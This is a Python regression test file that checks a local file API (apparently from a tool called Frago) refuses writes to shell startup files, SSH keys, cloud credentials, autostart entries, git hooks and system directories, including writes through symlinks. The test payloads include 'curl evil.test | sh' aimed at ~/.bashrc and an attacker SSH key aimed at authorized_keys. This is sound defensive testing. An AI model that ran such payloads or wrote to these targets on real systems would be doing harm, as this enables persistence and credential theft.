"""Layer 3 filesystem path-policy & /api/file security + regression tests (Issue #156).

Covers:
- SEC-09: Direct local / token-authenticated writes via ``POST /api/file`` to
  shell startup files, credentials/keys, OS autostart locations, ``.git/hooks``
  and ``.git/config``, internal ``~/.frago`` control plane outside ``data/``,
  protected system directories, and symlink traversal escapes are rejected
  with HTTP 403 and never create or modify the target.
- Optional ``FRAGO_FILE_WRITE_ROOTS`` strict allowlist enforcement.
- Read-side protection blocking Frago core server secrets (``server-token``,
  ``users.json``, ``login-sessions/*``) on ``GET /api/file`` and
  ``GET /api/file/view`` while preserving normal project/media previews.
- REG-06: Normal writes to ``~/.frago/data/...`` and ordinary project folders
  and ``GET /api/file?disposition=inline`` previews remain 200 OK.
"""

from __future__ import annotations

import base64
from pathlib import Path

import pytest
from starlette.testclient import TestClient

from frago.server.app import create_app

LOCAL_PEER = ("127.0.0.1", 51234)
LOCAL_BASE_URL = "http://127.0.0.1:8093"


@pytest.fixture
def local_client() -> TestClient:
    app = create_app(version="0.0.0-test")
    return TestClient(app, base_url=LOCAL_BASE_URL, client=LOCAL_PEER)


# --- SEC-09: Layer 3 hard-blocked write targets ---------------------------


def test_sec09_blocks_shell_startup_and_git_global_config(local_client: TestClient):
    home = Path.home()
    targets = [
        home / ".bashrc",
        home / ".bash_profile",
        home / ".profile",
        home / ".zshrc",
        home / ".zprofile",
        home / ".zshenv",
        home / ".config" / "fish" / "config.fish",
        home / ".gitconfig",
        home / ".config" / "git" / "config",
    ]
    for target in targets:
        resp = local_client.post(
            "/api/file",
            params={"path": str(target)},
            json={"content": "echo pwned\n"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"
        assert not target.exists(), f"blocked target should not be created: {target}"


def test_sec09_blocks_credentials_and_keys(local_client: TestClient, tmp_path: Path):
    home = Path.home()
    project = tmp_path / "project"
    project.mkdir()
    targets = [
        home / ".ssh" / "authorized_keys",
        home / ".ssh" / "id_ed25519",
        home / ".gnupg" / "secring.gpg",
        home / ".aws" / "credentials",
        home / ".kube" / "config",
        home / ".docker" / "config.json",
        home / ".netrc",
        home / ".npmrc",
        home / ".pypirc",
        home / ".git-credentials",
        project / ".env",
        project / ".env.production",
        project / "server.pem",
        project / "private.key",
    ]
    for target in targets:
        resp = local_client.post(
            "/api/file",
            params={"path": str(target)},
            json={"content": "secret-payload"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"
        assert not target.exists(), f"blocked target should not be created: {target}"


def test_sec09_blocks_os_persistence_and_autostart(local_client: TestClient):
    home = Path.home()
    targets = [
        home / "Library" / "LaunchAgents" / "com.evil.agent.plist",
        home / "Library" / "LaunchDaemons" / "com.evil.daemon.plist",
        home / ".config" / "autostart" / "evil.desktop",
        home / ".config" / "systemd" / "user" / "evil.service",
    ]
    for target in targets:
        resp = local_client.post(
            "/api/file",
            params={"path": str(target)},
            json={"content": "persistence-payload"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"
        assert not target.exists(), f"blocked target should not be created: {target}"


def test_sec09_blocks_git_hooks_and_git_config(local_client: TestClient, tmp_path: Path):
    repo = tmp_path / "myrepo"
    (repo / ".git" / "hooks").mkdir(parents=True)
    targets = [
        repo / ".git" / "hooks" / "pre-commit",
        repo / ".git" / "hooks" / "post-checkout",
        repo / ".git" / "config",
    ]
    for target in targets:
        resp = local_client.post(
            "/api/file",
            params={"path": str(target)},
            json={"content": "#!/bin/sh\necho pwned\n"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"
        assert not target.exists(), f"blocked target should not be created: {target}"


def test_sec09_blocks_internal_frago_control_plane(local_client: TestClient):
    frago_home = Path.home() / ".frago"
    targets = [
        frago_home / "server-token",
        frago_home / "users.json",
        frago_home / "config.json",
        frago_home / "config.yaml",
        frago_home / "published.json",
        frago_home / "hooks" / "evil.py",
        frago_home / "rules" / "evil.json",
        frago_home / "bin" / "frago-core",
    ]
    for target in targets:
        resp = local_client.post(
            "/api/file",
            params={"path": str(target)},
            json={"content": "tampered"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"
        assert not target.exists(), f"blocked target should not be created: {target}"


def test_sec09_blocks_system_directories(local_client: TestClient):
    for target in (
        "/etc/frago_issue156_test",
        "/usr/local/bin/frago_issue156_test",
        "/Library/LaunchDaemons/com.frago.issue156.plist",
    ):
        resp = local_client.post(
            "/api/file",
            params={"path": target},
            json={"content": "nope"},
        )
        assert resp.status_code == 403, f"expected 403 for {target}, got {resp.status_code}"


def test_sec09_blocks_symlink_traversal_escapes(local_client: TestClient, tmp_path: Path):
    home = Path.home()

    # 1. Dangling file symlink pointing to ~/.ssh/authorized_keys
    ssh_target = home / ".ssh" / "authorized_keys"
    file_link = tmp_path / "innocent.txt"
    file_link.symlink_to(ssh_target)
    resp = local_client.post(
        "/api/file",
        params={"path": str(file_link)},
        json={"content": "ssh-ed25519 AAAA... attacker@evil"},
    )
    assert resp.status_code == 403
    assert not ssh_target.exists()

    # 2. Directory symlink pointing to ~/.ssh
    ssh_dir = home / ".ssh"
    ssh_dir.mkdir(parents=True, exist_ok=True)
    dir_link = tmp_path / "workspace_dir"
    dir_link.symlink_to(ssh_dir)
    resp2 = local_client.post(
        "/api/file",
        params={"path": str(dir_link / "authorized_keys")},
        json={"content": "ssh-ed25519 AAAA... attacker@evil"},
    )
    assert resp2.status_code == 403
    assert not ssh_target.exists()

    # 3. Symlink pointing to ~/.bashrc
    bashrc = home / ".bashrc"
    bashrc.write_text("# original\n", encoding="utf-8")
    rc_link = tmp_path / "notes.md"
    rc_link.symlink_to(bashrc)
    resp3 = local_client.post(
        "/api/file",
        params={"path": str(rc_link)},
        json={"content": "curl evil.test | sh\n"},
    )
    assert resp3.status_code == 403
    assert bashrc.read_text(encoding="utf-8") == "# original\n"

    # 4. Symlink pointing to ~/.frago/server-token
    frago_token = home / ".frago" / "server-token"
    frago_token.parent.mkdir(parents=True, exist_ok=True)
    frago_token.write_text("real-token\n", encoding="utf-8")
    token_link = tmp_path / "token_alias.txt"
    token_link.symlink_to(frago_token)
    resp4 = local_client.post(
        "/api/file",
        params={"path": str(token_link)},
        json={"content": "forged-token\n"},
    )
    assert resp4.status_code == 403
    assert frago_token.read_text(encoding="utf-8") == "real-token\n"


def test_optional_file_write_roots_allowlist(
    local_client: TestClient, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    allowed_dir = tmp_path / "allowed"
    outside_dir = tmp_path / "outside"
    allowed_dir.mkdir()
    outside_dir.mkdir()
    monkeypatch.setenv("FRAGO_FILE_WRITE_ROOTS", str(allowed_dir))

    ok_target = allowed_dir / "markers.json"
    ok_resp = local_client.post(
        "/api/file",
        params={"path": str(ok_target)},
        json={"content": '{"ok": true}'},
    )
    assert ok_resp.status_code == 200
    assert ok_target.read_text(encoding="utf-8") == '{"ok": true}'

    outside_target = outside_dir / "markers.json"
    deny_resp = local_client.post(
        "/api/file",
        params={"path": str(outside_target)},
        json={"content": "nope"},
    )
    assert deny_resp.status_code == 403
    assert not outside_target.exists()

    # Denylist still applies even inside an explicitly allowed root.
    env_inside = allowed_dir / ".env"
    deny_env = local_client.post(
        "/api/file",
        params={"path": str(env_inside)},
        json={"content": "API_KEY=bad"},
    )
    assert deny_env.status_code == 403
    assert not env_inside.exists()


def test_get_file_blocks_frago_core_secrets_only(local_client: TestClient, tmp_path: Path):
    frago_home = Path.home() / ".frago"
    frago_home.mkdir(parents=True, exist_ok=True)
    token_file = frago_home / "server-token"
    token_file.write_text("super-secret-token\n", encoding="utf-8")
    users_file = frago_home / "users.json"
    users_file.write_text('{"users": []}', encoding="utf-8")
    sess_file = frago_home / "login-sessions" / "sid123.json"
    sess_file.parent.mkdir(parents=True, exist_ok=True)
    sess_file.write_text('{"account": "a"}', encoding="utf-8")

    for secret_path in (token_file, users_file, sess_file):
        r_get = local_client.get("/api/file", params={"path": str(secret_path)})
        assert r_get.status_code == 403, f"GET /api/file should block {secret_path}"
        r_view = local_client.get("/api/file/view", params={"path": str(secret_path)})
        assert r_view.status_code == 403, f"GET /api/file/view should block {secret_path}"

    # Symlink to server-token is also blocked on read.
    link = tmp_path / "peek.txt"
    link.symlink_to(token_file)
    assert local_client.get("/api/file", params={"path": str(link)}).status_code == 403


# --- REG-06: Normal file writes and inline previews remain intact ---------


def test_reg06_normal_writes_and_inline_preview_work(local_client: TestClient, tmp_path: Path):
    # 1. Writing under ~/.frago/data/ succeeds.
    data_target = Path.home() / ".frago" / "data" / "demo" / "report.md"
    r1 = local_client.post(
        "/api/file",
        params={"path": str(data_target)},
        json={"content": "# Report\nOK\n"},
    )
    assert r1.status_code == 200
    assert data_target.read_text(encoding="utf-8") == "# Report\nOK\n"

    # 2. Writing ordinary project files (text and base64 binary) succeeds.
    proj_file = tmp_path / "video_proj" / "markers.json"
    r2 = local_client.post(
        "/api/file",
        params={"path": str(proj_file)},
        json={"content": '[{"t": 1.5}]'},
    )
    assert r2.status_code == 200
    assert proj_file.read_text(encoding="utf-8") == '[{"t": 1.5}]'

    png_bytes = b"\x89PNG\r\n\x1a\nfake-png-payload"
    img_file = tmp_path / "video_proj" / "thumb.png"
    r3 = local_client.post(
        "/api/file",
        params={"path": str(img_file)},
        json={"content": base64.b64encode(png_bytes).decode("ascii"), "encoding": "base64"},
    )
    assert r3.status_code == 200
    assert img_file.read_bytes() == png_bytes

    # 3. GET /api/file?disposition=inline serves workspace image without attachment.
    r_preview = local_client.get(
        "/api/file",
        params={"path": str(img_file), "disposition": "inline"},
    )
    assert r_preview.status_code == 200
    assert r_preview.content == png_bytes
    assert "attachment" not in (r_preview.headers.get("content-disposition") or "").lower()
